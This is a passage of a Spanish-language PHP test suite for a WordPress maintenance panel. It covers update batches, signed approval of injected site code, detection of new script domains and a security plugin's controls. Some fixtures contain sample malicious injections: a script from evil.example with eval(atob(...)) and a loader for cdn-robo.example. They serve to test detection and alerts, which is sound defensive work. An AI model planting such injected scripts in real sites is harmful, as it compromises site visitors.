        $this->assertSame(['ok', 'ok', 'revertido', 'ok'], array_column($e->items, 'estado'));
        $this->assertSame('con_errores', $e->estado);
        // Un paso por job: copia de BD + 4 ítems
        Queue::assertPushed(ActualizarSitio::class, 5);
        $this->assertTrue($e->copia_bd);
        [$informe] = $this->correos();
        $this->assertStringStartsWith('watchWP · Informe de mantenimiento', $informe->getSubject());
        $this->assertStringContainsString('Plugin A 1.0 → 1.1: actualizado', $informe->getTextBody());
        $this->assertStringContainsString('Tema 2.0 → 2.1: ✖ falló y se revirtió (HTTP 500)', $informe->getTextBody());
        $this->assertStringContainsString('WordPress 6.8 → 6.9: actualizado', $informe->getTextBody());
        $this->assertStringContainsString('Traducciones (3 paquetes): actualizado', $informe->getTextBody());
        $this->assertStringContainsString('ACME: con errores (copias en el sitio: 1.5 MB)', $informe->getTextBody());
        $html = $informe->getHtmlBody();
        $this->assertStringContainsString('Necesitan atención', $html);
        $this->assertStringContainsString('falló y se revirtió', $html);
        $this->assertStringContainsString('HTTP 500', $html);
    }

    public function test_si_el_proceso_muere_a_mitad_se_retoma_el_trabajo_del_sitio(): void
    {
        Http::fake(function (Request $req) {
            return match (true) {
                str_ends_with($req->url(), '/job') && $req['job'] === 'trabajoqueseguiaenelsitio123' => Http::response(['success' => true, 'status' => 'done', 'result' => ['success' => true, 'verified' => true]]),
                str_ends_with($req->url(), '/status') => Http::response(['success' => true, 'data' => []]),
                default => Http::response(['success' => true, 'verified' => true]),
            };
        });
        $e = $this->lote(['a/a.php', 'b/b.php'], false);
        $e->update(['estado' => 'en_curso', 'job_remoto' => 'trabajoqueseguiaenelsitio123']);
        $e->marcarItem(0, 'en_curso');

        $this->procesar($e);

        $e->refresh();
        $this->assertSame('completada', $e->estado);
        $this->assertSame(['ok', 'ok'], array_column($e->items, 'estado'));
        $this->assertNull($e->job_remoto);
        // a/a.php no se vuelve a lanzar: solo se recoge su resultado
        $this->assertCount(1, Http::recorded(fn (Request $req) => str_ends_with($req->url(), '/update')));
    }

    public function test_un_lote_atascado_se_da_por_cortado_avisa_y_cierra_la_ronda(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        Http::fake(['*' => Http::response(self::PORTADA_WP, 200)]);
        $e = $this->lote(['a/a.php', 'b/b.php'], false);
        $e->update(['ronda' => '2026-10-20 23:00', 'estado' => 'en_curso', 'progreso' => 'Actualizando a/a.php…']);
        $e->marcarItem(0, 'en_curso');
        \DB::table('panel_ejecuciones')->update(['updated_at' => now()->subHours(2)]);

        $this->artisan('webminder:vigilar');

        $e->refresh();
        $this->assertSame('interrumpida', $e->estado);
        $this->assertSame(['error', 'pendiente'], array_column($e->items, 'estado'));
        $asuntos = array_map(fn ($c) => $c->getSubject(), $this->correos());
        $this->assertSame(['watchWP · ⚠ Actualización interrumpida en ACME', 'watchWP · Informe de mantenimiento 2026-10-20'], $asuntos);
    }

    /** Par de claves fijo de pruebas (el mismo que usa la prueba del plugin Injerto). */
    private function clavesInjerto(): string
    {
        $par = sodium_crypto_sign_seed_keypair(str_repeat('p', 32));
        config(['services.injerto.clave_privada' => base64_encode(sodium_crypto_sign_secretkey($par)),
            'services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);

        return sodium_crypto_sign_publickey($par);
    }

    public function test_la_firma_del_panel_sigue_el_formato_que_comprueba_injerto(): void
    {
        $publica = $this->clavesInjerto();

        $firma = InjertoService::firmar(0, ['head' => '<meta name="x">']);

        // Mismo literal que en la prueba del plugin: si cambia el formato, fallan los dos
        $mensaje = 'injerto|0|{"head":"<meta name=\"x\">","body":"","footer":"","jsonld":""}';
        $this->assertTrue(sodium_crypto_sign_verify_detached(base64_decode($firma), $mensaje, $publica));
    }

    public function test_una_solicitud_de_injerto_llega_por_la_ingesta_y_avisa_una_vez(): void
    {
        $this->clavesInjerto();
        $evento = ['local_id' => 9, 'occurred_at' => '2026-10-20T10:00:00Z', 'action' => 'injerto_solicitud', 'severity' => 'critical', 'details' => [
            'id' => 'abc123', 'ambito' => 0, 'ambito_nombre' => 'toda la web', 'usuario' => 'ana <ana@acme.test>', 'ip' => '1.2.3.4',
            'valores' => ['footer' => '<script src="https://evil.example/x.js"></script><script>eval(atob("x"))</script>'], 'anteriores' => [],
        ]];

        $this->ingesta([$evento])->assertOk();
        $this->ingesta([$evento])->assertOk(); // reenvío del worker

        $s = InjertoSolicitud::sole();
        $this->assertSame('pendiente', $s->estado);
        [$correo] = $this->correos();
        $this->assertStringContainsString('evil.example', $correo->getTextBody());
        $this->assertStringContainsString('⚠ ATENCIÓN, contiene: eval(, atob(', $correo->getTextBody());
        $this->assertStringContainsString(route('webminder-panel.injerto.show', $s), $correo->getTextBody());
        $this->assertCount(1, $this->correos());
    }

    public function test_aprobar_envia_el_codigo_firmado_a_la_web_y_acepta_sus_dominios(): void
    {
        $publica = $this->clavesInjerto();
        Http::fake(['acme.test/*' => Http::response(['success' => true])]);
        $s = InjertoSolicitud::create(['sitio_id' => $this->sitio->id, 'remoto_id' => 'abc123', 'ambito' => 5, 'ambito_nombre' => 'Inicio',
            'valores' => InjertoService::normalizar(['head' => '<script src="https://www.googletagmanager.com/gtm.js"></script>'])]);
        $usuario = User::factory()->create();

        $this->actingAs($usuario)->post(route('webminder-panel.injerto.aprobar', $s))->assertRedirect();

        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/injerto') && $req['aprobar'] === true && $req['id'] === 'abc123'
            && sodium_crypto_sign_verify_detached(base64_decode($req['firma']), InjertoService::mensaje(5, $req['valores']), $publica));
        $this->assertSame('aprobada', $s->refresh()->estado);
        $this->assertSame($usuario->id, $s->decidida_por);
        $this->assertContains('www.googletagmanager.com', $this->sitio->refresh()->dominios_scripts['conocidos']);
        $this->actingAs($usuario)->post(route('webminder-panel.injerto.rechazar', $s))->assertStatus(409);
    }

    public function test_la_vigilancia_avisa_de_un_dominio_de_script_nuevo_solo_en_webs_con_injerto(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        $base = '<html><head><script src="https://acme.test/wp-includes/x.js"></script><script src="https://www.googletagmanager.com/gtm.js"></script>'
            . '<script type="application/ld+json">{"sameAs":"https://facebook.com/acme"}</script><script>var c={"u":"https:\/\/acme.test\/a"};</script></head></html>';
        $inyectado = str_replace('</head>', '<script>var s=document.createElement("script");s.src="https:\/\/cdn-robo.example\/s.js";</script></head>', $base);
        Http::fake(['acme.test/*' => Http::sequence()->push($base)->push($inyectado)->push($inyectado)]);
        $this->sitio->update(['tiene_injerto' => true]);

        $this->artisan('webminder:vigilar');
        $this->assertSame(['www.googletagmanager.com'], $this->sitio->refresh()->dominios_scripts['conocidos']); // ni la propia web ni el JSON-LD
        $this->assertSame([], $this->correos());

        $this->artisan('webminder:vigilar');
        $this->artisan('webminder:vigilar'); // sigue ahí: no repite el aviso
        $correos = $this->correos();
        $this->assertCount(1, $correos);
        $this->assertStringContainsString('cdn-robo.example', $correos[0]->getTextBody());

        $usuario = User::factory()->create();
        $this->actingAs($usuario)->get(route('webminder-panel.injerto.index'))->assertOk()->assertSee('cdn-robo.example');
        $this->actingAs($usuario)->post(route('webminder-panel.injerto.dominio', $this->sitio), ['dominio' => 'cdn-robo.example', 'accion' => 'aceptar']);
        $this->assertSame([], $this->sitio->refresh()->dominios_scripts['avisados']);

        $this->sitio->update(['tiene_injerto' => false, 'dominios_scripts' => null]);
        Http::fake(['acme.test/*' => Http::response($inyectado)]);
        $this->artisan('webminder:vigilar');
        $this->assertNull($this->sitio->refresh()->dominios_scripts); // sin Injerto no se vigila
    }

    public function test_una_pagina_que_no_es_la_web_no_da_avisos_y_el_aviso_guarda_donde_se_vio(): void
    {
        config(['services.avisos.email' => 'yo@ongoing.test', 'mail.from.address' => 'watch@ongoing.test']);
        $this->sitio->update(['tiene_injerto' => true, 'dominios_scripts' => ['conocidos' => [], 'avisados' => []]]);
        $injerto = app(InjertoService::class);

        // Como en ccmir-mir.com: llegó la página por defecto de Plesk en vez de WordPress
        $plesk = '<html><head><script src="https://assets.plesk.com/static/default-website-content/public/default-server-index.js"></script>'
            . '<script>var u="https://support.plesk.com/hc/en-us";</script></head></html>';
        $injerto->revisarScripts($this->sitio, $plesk, 'https://acme.test/?watchwp=1');
        $wp = '<html><head><script src="https://acme.test/wp-includes/x.js"></script><script id="malo">var s="https://cdn-robo.example/s.js";</script></head></html>';
        $injerto->revisarScripts($this->sitio, $wp, 'https://otra-web.example/'); // redirigió fuera
        $this->assertSame([], $this->sitio->refresh()->dominios_scripts['avisados']);
        $this->assertSame([], $this->correos());

        $injerto->revisarScripts($this->sitio, $wp, 'https://www.acme.test/?watchwp=2');
        $estado = $this->sitio->refresh()->dominios_scripts;
        $this->assertSame(['cdn-robo.example'], $estado['avisados']);
        $this->assertStringContainsString('<script id="malo">', $estado['evidencias']['cdn-robo.example']['fragmento']);
        $this->assertStringContainsString('<script id="malo">', $this->correos()[0]->getTextBody());

        $this->actingAs(User::factory()->create())->post(route('webminder-panel.injerto.dominio', $this->sitio), ['dominio' => 'cdn-robo.example', 'accion' => 'olvidar']);
        $this->assertArrayNotHasKey('cdn-robo.example', $this->sitio->refresh()->dominios_scripts['evidencias']);
    }

    public function test_localizar_pide_al_worker_donde_esta_el_dominio_y_lo_muestra(): void
    {
        $this->sitio->update(['tiene_injerto' => true, 'dominios_scripts' => ['conocidos' => [], 'avisados' => ['cdn-robo.example']]]);
        $usuario = User::factory()->create();
        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.5.1'], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        $this->actingAs($usuario)->get(route('webminder-panel.injerto.index'))->assertSee('Localizar necesita el worker 2.6');

        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.6.0'], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        Http::fake(['acme.test/*' => Http::response(['success' => true, 'dominio' => 'cdn-robo.example', 'archivos_revisados' => 900,
            'portada' => ['navegador' => ['codigo' => 200, 'aparece' => true, 'trozo' => '', 'wordpress' => true]],
            'hallado' => [['donde' => 'Base de datos · opción widget_custom_html', 'trozo' => '<script src="https://cdn-robo.example/s.js">']]])]);

        $this->actingAs($usuario)->from(route('webminder-panel.injerto.index'))
            ->post(route('webminder-panel.injerto.localizar', $this->sitio), ['dominio' => 'cdn-robo.example'])->assertRedirect(route('webminder-panel.injerto.index'));
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/localizar') && $req['dominio'] === 'cdn-robo.example');
        $this->actingAs($usuario)->get(route('webminder-panel.injerto.index'))->assertSee('🔎 Localizar')
            ->assertSee('opción widget_custom_html')->assertSee('SÍ aparece');

        // Solo dominios avisados: no sirve para buscar cualquier cosa en la web
        $this->actingAs($usuario)->post(route('webminder-panel.injerto.localizar', $this->sitio), ['dominio' => 'otra.example'])->assertNotFound();
    }

    public function test_php_por_debajo_de_8_1_es_riesgo_alto(): void
    {
        $estado = fn ($php) => new EstadoSitio(['datos' => ['php_version' => $php, 'security_audit' => ['score' => 95, 'checks' => []]]]);
        $this->assertSame(49, $estado('8.0.30')->puntuacionSeguridad());
        $this->assertSame('danger', $estado('7.4.33')->seguridad()['checks'][0]['status']);
        $this->assertSame(95, $estado('8.1.0')->puntuacionSeguridad());
        $this->assertSame(100, (new EstadoSitio(['datos' => []]))->puntuacionSeguridad()); // sin dato no penaliza
    }

    public function test_el_correo_de_prueba_lo_manda_la_web_y_se_ve_si_el_ultimo_envio_fallo(): void
    {
        $usuario = User::factory()->create();
        Http::fake(['acme.test/*' => Http::sequence()
            ->push(['success' => false, 'error' => 'SMTP Error: Could not authenticate.'])
            ->push(['success' => true, 'data' => ['worker_version' => '2.8.0', 'correo' => ['ultimo_ok' => time() - 86400, 'ultimo_error' => time(), 'error' => 'SMTP Error: Could not authenticate.', 'via' => 'smtp']]])]);

        $this->actingAs($usuario)->from(route('webminder-panel.sitios.show', $this->sitio))
            ->post(route('webminder-panel.sitios.probar-correo', $this->sitio))
            ->assertSessionHas('error', 'La web no pudo enviar el correo: SMTP Error: Could not authenticate.');
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/probar-correo') && $req['para'] === $usuario->email);
        $this->actingAs($usuario)->get(route('webminder-panel.sitios.show', $this->sitio))
            ->assertSee('El último envío falló')->assertSee('Could not authenticate');
    }

    public function test_reinstalar_lanza_un_lote_solo_con_los_plugins_de_wordpress_org(): void
    {
        $usuario = User::factory()->create();
        $plugins = [
            ['file' => 'akismet/akismet.php', 'name' => 'Akismet', 'version' => '5.3', 'wporg' => true],
            ['file' => 'elementor-pro/elementor-pro.php', 'name' => 'Elementor Pro', 'version' => '3.20', 'wporg' => false],
        ];
        Http::fake(fn (Request $req) => str_ends_with($req->url(), '/status')
            ? Http::response(['success' => true, 'data' => ['worker_version' => '2.9.0', 'plugins_list' => $plugins]])
            : Http::response(['success' => true, 'verified' => true, 'message' => 'Reinstalado']));
        Queue::fake();

        $this->actingAs($usuario)->post(route('webminder-panel.sitios.reinstalar-plugins', $this->sitio))->assertRedirect();
        $e = Ejecucion::sole();
        $this->assertSame(['akismet/akismet.php'], array_column($e->items, 'item'));
        $this->assertSame('5.3', $e->items[0]['hasta']);
        $this->vaciarCola();

        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/update') && $req['item'] === 'akismet/akismet.php' && $req['reinstall'] === true);
        $this->assertSame('ok', $e->refresh()->items[0]['estado']);
        // Con un lote en marcha no se lanza otro
        Ejecucion::create(['sitio_id' => $this->sitio->id, 'copia_bd' => false, 'items' => [], 'estado' => 'en_curso']);
        $this->actingAs($usuario)->post(route('webminder-panel.sitios.reinstalar-plugins', $this->sitio))->assertSessionHas('error');
    }

    public function test_reinstalar_temas_lanza_un_lote_solo_con_los_temas_de_wordpress_org(): void
    {
        $usuario = User::factory()->create();
        $temas = [
            ['slug' => 'astra', 'name' => 'Astra', 'version' => '4.8', 'wporg' => true],
            ['slug' => 'astra-child', 'name' => 'Astra Child', 'version' => '1.0', 'wporg' => false],
        ];
        Http::fake(fn (Request $req) => str_ends_with($req->url(), '/status')
            ? Http::response(['success' => true, 'data' => ['worker_version' => '2.11.0', 'themes' => $temas]])
            : Http::response(['success' => true, 'verified' => true, 'message' => 'Reinstalado']));
        Queue::fake();

        $this->actingAs($usuario)->post(route('webminder-panel.sitios.reinstalar-plugins', $this->sitio), ['tipo' => 'theme'])->assertRedirect();
        $this->assertSame([['theme', 'astra', '4.8']], array_map(fn ($i) => [$i['tipo'], $i['item'], $i['hasta']], Ejecucion::sole()->items));
        $this->vaciarCola();
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/update') && $req['type'] === 'theme' && $req['item'] === 'astra' && $req['reinstall'] === true);
        $this->actingAs($usuario)->post(route('webminder-panel.sitios.reinstalar-plugins', $this->sitio), ['tipo' => 'core'])->assertSessionHasErrors('tipo');

        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.11.0', 'themes' => $temas], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        $this->actingAs($usuario)->get(route('webminder-panel.sitios.show', $this->sitio))->assertSee('Reinstalar los temas gratuitos (1)');
    }

    public function test_la_lista_busca_y_los_sitios_se_editan_y_eliminan(): void
    {
        $usuario = User::factory()->create();
        $otro = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Delvy', 'url' => 'https://delvy.test/', 'activo' => true, 'estado' => 'sin_verificar']);

        $this->actingAs($usuario)->get(route('webminder-panel.sitios.index', ['q' => 'delvy']))->assertOk()->assertSee('delvy.test')->assertDontSee('acme.test');
        $this->actingAs($usuario)->get(route('webminder-panel.sitios.index', ['q' => 'Ana']))->assertSee('delvy.test')->assertSee('acme.test');
        $this->actingAs($usuario)->get(route('webminder-panel.sitios.edit', $this->sitio))->assertOk()->assertSee('https://acme.test/');

        $this->sitio->update(['estado' => 'offline', 'caida_desde' => now()]);
        $datos = ['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'ACME bien', 'url' => 'https://acme-bien.test/', 'tecnologia' => 'WordPress'];
        $this->actingAs($usuario)->put(route('webminder-panel.sitios.update', $this->sitio), [...$datos, 'url' => 'https://delvy.test/'])->assertSessionHasErrors('url');
        $this->actingAs($usuario)->put(route('webminder-panel.sitios.update', $this->sitio), $datos)->assertRedirect(route('webminder-panel.sitios.show', $this->sitio));
        $this->sitio->refresh();
        $this->assertSame(['ACME bien', 'https://acme-bien.test/', 'sin_verificar', null], [$this->sitio->nombre, $this->sitio->url, $this->sitio->estado, $this->sitio->caida_desde]);
        $this->assertNotNull($this->sitio->credencial, 'editar no toca las credenciales');

        $this->actingAs($usuario)->delete(route('webminder-panel.sitios.destroy', $otro))->assertRedirect(route('webminder-panel.sitios.index'));
        $this->assertNull(SitioWeb::find($otro->id));
        $this->assertNotNull(SitioWeb::find($this->sitio->id));
    }

    public function test_cerrar_sesiones_y_forzar_contrasena_se_piden_al_worker(): void
    {
        $usuario = User::factory()->create();
        Http::fake(['acme.test/*' => Http::response(['success' => true, 'message' => 'Sesiones cerradas.'])]);

        $this->actingAs($usuario)->post(route('webminder-panel.sitios.sesiones', $this->sitio), ['accion' => 'forzar_clave'])->assertSessionHas('success', 'Sesiones cerradas.');
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/sesiones') && $req['accion'] === 'forzar_clave');
        $this->actingAs($usuario)->post(route('webminder-panel.sitios.sesiones', $this->sitio), ['accion' => 'claves'])->assertSessionHas('success');
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/sesiones') && $req['accion'] === 'claves');
        $this->actingAs($usuario)->post(route('webminder-panel.sitios.sesiones', $this->sitio), ['accion' => 'borrar_todo'])->assertSessionHasErrors('accion');

        EstadoSitio::create(['sitio_id' => $this->sitio->id, 'estado' => 'online', 'datos' => ['worker_version' => '2.9.0', 'plugins_list' => [['file' => 'a/a.php', 'name' => 'A', 'version' => '1', 'wporg' => true]]], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
        $this->actingAs($usuario)->get(route('webminder-panel.sitios.show', $this->sitio))
            ->assertSee('Reinstalar todos los plugins gratuitos (1)')->assertSee('Forzar restablecimiento')->assertSee('Desconectar a todos');
    }

    public function test_la_pagina_de_una_solicitud_se_ve_con_su_codigo(): void
    {
        $s = InjertoSolicitud::create(['sitio_id' => $this->sitio->id, 'remoto_id' => 'abc', 'ambito' => 0, 'ambito_nombre' => 'toda la web',
            'valores' => InjertoService::normalizar(['body' => '<noscript>gtm</noscript>'])]);

        $this->actingAs(User::factory()->create())->get(route('webminder-panel.injerto.show', $s))
            ->assertOk()->assertSee('Aprobar y publicar')->assertSee('&lt;noscript&gt;gtm', false);
    }

    /** cerrojo.php de pruebas en un archivo temporal, como el que se sube al panel. */
    private function cerrojoEnPanel(string $version): string
    {
        $archivo = tempnam(sys_get_temp_dir(), 'cerrojo');
        file_put_contents($archivo, "<?php\n/**\n * Plugin Name: Cerrojo\n * Version: {$version}\n */\n");
        config(['services.cerrojo.archivo' => $archivo]);

        return file_get_contents($archivo);
    }

    private function estadoCerrojo(SitioWeb $sitio, ?array $cerrojo, ?string $worker = '2.5.1'): void
    {
        EstadoSitio::create(['sitio_id' => $sitio->id, 'estado' => 'online', 'datos' => ['cerrojo' => $cerrojo, 'worker_version' => $worker], 'metricas' => [], 'codigo_http' => 200, 'tiempo_respuesta_ms' => 0]);
    }

    public function test_instalar_cerrojo_envia_el_codigo_firmado_con_la_clave_del_panel(): void
    {
        $publica = $this->clavesInjerto();
        $codigo = $this->cerrojoEnPanel('1.5.0');
        Http::fake(['acme.test/*' => Http::response(['success' => true, 'version' => '1.5.0'])]);

        $this->actingAs(User::factory()->create())->post(route('webminder-panel.cerrojo.instalar', $this->sitio))
            ->assertRedirect()->assertSessionHas('success');

        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/cerrojo') && $req['accion'] === 'instalar' && $req['codigo'] === $codigo
            && sodium_crypto_sign_verify_detached(base64_decode($req['firma']), 'cerrojo|codigo|' . hash('sha256', $codigo), $publica));
    }

    public function test_abrir_la_instalacion_firma_el_dominio_de_cerrojo_y_caduca(): void
    {
        $publica = $this->clavesInjerto();
        // El dominio que usa Cerrojo (su home_url) manda sobre la URL dada de alta en el panel
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.5.0', 'mu_plugin' => true, 'pending' => 0, 'permiso_hasta' => 0, 'apartados' => [], 'host' => 'www.acme.test']);
        Http::fake(['acme.test/*' => Http::response(['success' => true])]);
        $usuario = User::factory()->create();

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.permitir', $this->sitio), ['minutos' => 60])->assertSessionHas('success');

        Http::assertSent(function (Request $req) use ($publica) {
            return str_ends_with($req->url(), '/cerrojo') && $req['accion'] === 'permiso' && abs($req['hasta'] - (time() + 3600)) < 5
                && sodium_crypto_sign_verify_detached(base64_decode($req['firma']), CerrojoService::mensajePermiso('www.acme.test', $req['hasta']), $publica);
        });
        // Mismo formato que cerrojo_mensaje_permiso() en el plugin
        $this->assertSame('cerrojo|instalar|www.acme.test|123', CerrojoService::mensajePermiso('WWW.acme.test', 123));

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.permitir', $this->sitio), ['minutos' => 100000])->assertSessionHasErrors('minutos');
        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.cerrar', $this->sitio))->assertSessionHas('success');
        Http::assertSent(fn (Request $req) => str_ends_with($req->url(), '/cerrojo') && $req['accion'] === 'permiso' && $req['hasta'] === 0);
    }

    public function test_actualizar_en_todas_solo_encola_las_webs_que_lo_necesitan(): void
    {
        Queue::fake();
        $this->cerrojoEnPanel('1.5.0');
        $otra = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Otra', 'url' => 'https://otra.test/', 'activo' => true, 'estado' => 'online']);
        $sin_datos = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Muda', 'url' => 'https://muda.test/', 'activo' => true, 'estado' => 'online']);
        $sin_cerrojo = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Nueva', 'url' => 'https://nueva.test/', 'activo' => true, 'estado' => 'online']);
        $worker_viejo = SitioWeb::create(['cliente_id' => $this->sitio->cliente_id, 'nombre' => 'Vieja', 'url' => 'https://vieja.test/', 'activo' => true, 'estado' => 'online']);
        $this->estadoCerrojo($worker_viejo, ['installed' => true, 'version' => '1.4.0', 'mu_plugin' => true, 'pending' => 0], null);
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.4.0', 'mu_plugin' => true, 'pending' => 0]);
        $this->estadoCerrojo($otra, ['installed' => true, 'version' => '1.5.0', 'mu_plugin' => true, 'pending' => 0]);
        $this->estadoCerrojo($sin_cerrojo, ['installed' => false]);

        $this->actingAs(User::factory()->create())->post(route('webminder-panel.cerrojo.todos'))->assertSessionHas('success');

        Queue::assertPushed(InstalarCerrojo::class, 2);
        Queue::assertPushed(InstalarCerrojo::class, fn ($j) => $j->sitioId === $this->sitio->id);
        Queue::assertPushed(InstalarCerrojo::class, fn ($j) => $j->sitioId === $sin_cerrojo->id);
    }

    public function test_la_pagina_de_cerrojo_dice_que_falta_el_worker_y_si_la_copia_subida_no_carga(): void
    {
        $this->cerrojoEnPanel('1.5.1');
        // Como ccmir-mir.com: zip 1.5 subido por Plugins, mu-plugins con la 1.4 y worker 2.4 (no dice su versión)
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.4.0', 'mu_plugin' => true, 'pending' => 0, 'copia_plugins' => '1.5.0'], null);

        $this->actingAs(User::factory()->create())->get(route('webminder-panel.cerrojo.index'))->assertOk()
            ->assertSee('actualiza el worker a 2.5')->assertSee('En plugins/cerrojo hay la 1.5.0')->assertSee('comprobar ahora')
            ->assertDontSee('Actualizar 1.5.1')->assertDontSee('necesita Cerrojo 1.5');
    }

    public function test_desde_el_panel_se_desbloquean_usuarios_y_se_autorizan_admins_con_firma(): void
    {
        $publica = $this->clavesInjerto();
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.6.0', 'mu_plugin' => true, 'pending' => 0, 'permiso_hasta' => 0, 'apartados' => [], 'host' => 'www.acme.test'], '2.7.0');
        Http::fake(['acme.test/*' => Http::response(['success' => true, 'usuarios' => [
            ['login' => 'maria', 'email' => 'maria@acme.test', 'roles' => ['editor'], 'fallos' => 5, 'bloqueado' => true, 'admin_confiado' => false, 'degradado' => null, 'cambiar_clave' => false],
            ['login' => 'fernando', 'email' => 'fernando@ongoing.es', 'roles' => ['subscriber'], 'fallos' => 0, 'bloqueado' => false, 'admin_confiado' => false, 'degradado' => time(), 'cambiar_clave' => false],
        ]])]);
        $usuario = User::factory()->create();

        $this->actingAs($usuario)->get(route('webminder-panel.cerrojo.index'))->assertSee(route('webminder-panel.cerrojo.usuarios', $this->sitio));
        $this->actingAs($usuario)->get(route('webminder-panel.cerrojo.usuarios', $this->sitio))->assertOk()
            ->assertSee('Bloqueado: 5 intentos')->assertSee('Cerrojo le quitó el rol de administrador')->assertSee('Desbloquear');

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.desbloquear', $this->sitio), ['login' => 'maria'])->assertSessionHas('success');
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/cerrojo') && $r['accion'] === 'desbloquear' && $r['login'] === 'maria');

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.admin', $this->sitio), ['login' => 'fernando'])->assertSessionHas('success');
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/cerrojo') && $r['accion'] === 'admin' && $r['login'] === 'fernando'
            && $r['hasta'] > time() && $r['hasta'] <= time() + 600
            && sodium_crypto_sign_verify_detached(base64_decode($r['firma']), CerrojoService::mensajeAdmin('www.acme.test', 'fernando', $r['hasta']), $publica));
        // Mismo formato que cerrojo_mensaje_admin() en el plugin
        $this->assertSame('cerrojo|admin|www.acme.test|fernando|123', CerrojoService::mensajeAdmin('WWW.acme.test', 'fernando', 123));
    }

    public function test_un_plugin_apartado_por_error_se_devuelve_con_firma(): void
    {
        $publica = $this->clavesInjerto();
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.9.4', 'mu_plugin' => true, 'pending' => 0, 'permiso_hasta' => 0, 'host' => 'www.acme.test', 'apartados' => [
            ['plugin' => 'plugins/revslider', 'fecha' => time(), 'restaurable' => true],
            ['plugin' => 'plugins/insert-php', 'fecha' => time(), 'restaurable' => false],
        ]], '2.14.0');
        Http::fake(['acme.test/*' => Http::response(['success' => true])]);
        $usuario = User::factory()->create();

        $html = $this->actingAs($usuario)->get(route('webminder-panel.cerrojo.index'))->assertOk()->getContent();
        $this->assertSame(1, substr_count($html, 'devolver y confiar'), 'solo el que no está prohibido');

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.restaurar', $this->sitio), ['plugin' => 'plugins/revslider'])->assertSessionHas('success');
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/cerrojo') && $r['accion'] === 'restaurar' && $r['plugin'] === 'plugins/revslider'
            && sodium_crypto_sign_verify_detached(base64_decode($r['firma']), CerrojoService::mensajeRestaurar('www.acme.test', 'plugins/revslider', $r['hasta']), $publica));
        // Mismo formato que cerrojo_mensaje_restaurar() en el plugin
        $this->assertSame('cerrojo|restaurar|www.acme.test|plugins/x|123', CerrojoService::mensajeRestaurar('WWW.acme.test', 'plugins/x', 123));
    }

    public function test_las_contrasenas_de_aplicacion_se_permiten_con_firma_y_se_vetan_sin_ella(): void
    {
        $publica = $this->clavesInjerto();
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.9.5', 'mu_plugin' => true, 'pending' => 0, 'permiso_hasta' => 0, 'host' => 'www.acme.test', 'apartados' => [], 'app_passwords' => 'no'], '2.15.0');
        Http::fake(['acme.test/*' => Http::response(['success' => true])]);
        $usuario = User::factory()->create();

        $this->assertStringContainsString('vetadas', $this->actingAs($usuario)->get(route('webminder-panel.cerrojo.index'))->assertOk()->getContent());

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.app-passwords', $this->sitio), ['permitir' => 1])->assertSessionHas('success');
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/cerrojo') && $r['accion'] === 'app_passwords' && $r['permitir'] === true
            && sodium_crypto_sign_verify_detached(base64_decode($r['firma']), CerrojoService::mensajeAppPasswords('www.acme.test'), $publica));

        $this->actingAs($usuario)->post(route('webminder-panel.cerrojo.app-passwords', $this->sitio), ['permitir' => 0])->assertSessionHas('success');
        Http::assertSent(fn (Request $r) => str_ends_with($r->url(), '/cerrojo') && $r['accion'] === 'app_passwords' && $r['permitir'] === false && !isset($r['firma']));
        // Mismo formato que cerrojo_mensaje_ap() en el plugin
        $this->assertSame('cerrojo|app_passwords|www.acme.test', CerrojoService::mensajeAppPasswords('WWW.acme.test'));
    }

    public function test_la_pagina_de_cerrojo_muestra_version_permiso_y_apartados(): void
    {
        $this->cerrojoEnPanel('1.5.0');
        $this->estadoCerrojo($this->sitio, ['installed' => true, 'version' => '1.4.0', 'mu_plugin' => true, 'pending' => 2, 'permiso_hasta' => time() + 600,
            'apartados' => [['plugin' => 'plugins/insert-headers-and-footers', 'fecha' => time()]], 'host' => 'acme.test']);

        $this->actingAs(User::factory()->create())->get(route('webminder-panel.cerrojo.index'))->assertOk()
